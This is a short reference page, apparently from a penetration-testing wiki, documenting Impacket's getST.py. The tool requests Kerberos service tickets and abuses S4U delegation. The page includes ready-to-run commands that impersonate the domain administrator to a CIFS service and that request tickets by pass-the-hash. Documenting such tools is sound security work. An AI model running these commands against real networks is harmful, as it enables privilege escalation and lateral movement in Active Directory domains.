---
authors: ShutdownRepo
category: impacket
---

# getST.py

[getST.py](https://github.com/fortra/impacket/blob/master/examples/getST.py) requests a Kerberos **Service Ticket** and saves it as a ccache. Beyond simple requests, it implements the S4U ([delegation](https://www.thehacker.recipes/ad/movement/kerberos/delegations)) abuses: `-impersonate` performs S4U2self + S4U2proxy to obtain a ticket to a service **on behalf of any user** (constrained delegation / RBCD).

## Commons

<!--@include: ./_auth-options.md-->

## Specificities

* positional `identity`: `[domain/]username[:password]` (the account used to request).
* `-spn SPN`: the target service (e.g. `cifs/host.domain.local`).
* `-impersonate USER`: impersonate this user via S4U2self (constrained delegation / RBCD abuse).
* `-additional-ticket`, `-self`, `-u2u`, `-force-forwardable`, `-altservice`: S4U/RBCD and AnySPN fine-tuning.
* `-renew`: renew the TGT used for authentication (set `-spn krbtgt/DOMAIN`).

```bash
# Constrained-delegation / RBCD impersonation of a user to CIFS
getST.py -spn 'cifs/target.domain.local' -impersonate 'administrator' -dc-ip "$DC_IP" 'DOMAIN/service$:password'
```

```bash
# Pass-the-hash to request a ST
getST.py -spn 'cifs/target' -hashes ':NThash' 'DOMAIN/user'
```

> [!TIP]
> Combine with [Pass-the-Ticket](https://www.thehacker.recipes/ad/movement/kerberos/ptt) to use the obtained ticket. For RBCD see [getusers/rbcd.py](rbcd.py.md).
